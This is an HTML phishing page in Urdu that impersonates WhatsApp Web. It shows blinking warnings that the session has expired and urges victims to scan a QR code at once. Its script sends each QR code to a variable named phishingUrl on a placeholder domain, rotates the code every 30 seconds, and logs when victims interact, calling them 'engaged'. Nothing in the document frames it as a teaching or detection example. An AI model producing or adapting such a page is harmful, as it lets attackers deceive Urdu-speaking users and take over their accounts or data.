<!DOCTYPE html>
<html lang="ur" dir="rtl">
<head>
    <meta charset="UTF-8">
    <title>وہاٹس ایپ - ویب سیشن</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body {
            background: #075e54;
            color: white;
            font-family: 'Segoe UI', Tahoma, sans-serif;
            margin: 0;
            padding: 20px;
            text-align: center;
        }
        .logo {
            width: 120px;
            margin: 20px auto;
        }
        .card {
            background: #0d3d3b;
            border-radius: 10px;
            padding: 30px;
            max-width: 400px;
            margin: 20px auto;
        }
        canvas {
            border: 3px solid #25d366;
            border-radius: 5px;
            margin: 15px 0;
        }
        .urdu {
            font-size: 18px;
            line-height: 2.2;
        }
        .button {
            background: #25d366;
            color: white;
            padding: 12px 25px;
            border: none;
            border-radius: 20px;
            font-size: 16px;
            cursor: pointer;
            margin-top: 10px;
        }
        .warning {
            color: #ffeb3b;
            font-size: 16px;
            animation: blink 1s infinite;
        }
        @keyframes blink {
            50% { opacity: 0.5; }
        }
    </style>
</head>
<body>
    <img src="https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg" class="logo" alt="WhatsApp">
    
    <div class="card">
        <h1 class="urdu">واٹس ایپ ویب سیشن</h1>
        <p class="warning urdu">⚠️ سیشن ختم ہو گیا! فوری اسکین لازمی!</p>
        
        <canvas id="qr-canvas" width="250" height="250"></canvas>
        
        <div class="urdu">
            <p>1. اوپر دیا گیا QR کوڈ اسکین کریں</p>
            <p>2. تم موبائل فون پر وہاٹس ایپ کھولیں</p>
            <p>3. Settings > WhatsApp Web میں جائیں</p>
            <p>4. کیمرے سے QR اسکین کریں</p>
        </div>
        
        <button class="button" onclick="refreshQR()">نیا QR کوڈ</button>
        <p style="font-size: 12px; margin-top: 15px; opacity: 0.7;">WhatsApp ویب سیشن 10 منٹ میں ختم ہو جائے گا</p>
    </div>

    <script src="https://cdnjs.cloudflare.com/ajax/libs/qrcode/1.5.3/qrcode.min.js"></script>
    <script>
        const sessionId = 'PAK-' + Math.random().toString(36).substr(2, 9);
        const phishingUrl = `https://yourdomain.com/scan/${sessionId}`;
        
        function generateQR() {
            QRCode.toCanvas(document.getElementById('qr-canvas'), phishingUrl, {
                width: 230,
                margin: 1,
                color: { dark: '#000000', light: '#FFFFFF' }
            });
        }
        
        function refreshQR() {
            generateQR();
            // Log when user requests new QR (they're engaged)
            fetch('/log-interaction', { method: 'POST', body: sessionId });
        }
        
        // Generate QR on load
        generateQR();
        
        // Auto-refresh every 30 seconds
        setInterval(() => {
            const newSession = 'PAK-' + Math.random().toString(36).substr(2, 9);
            const newUrl = `https://yourdomain.com/scan/${newSession}`;
            QRCode.toCanvas(document.getElementById('qr-canvas'), newUrl, {
                width: 230,
                margin: 1
            });
        }, 30000);
    </script>
</body>
</html># whtspp
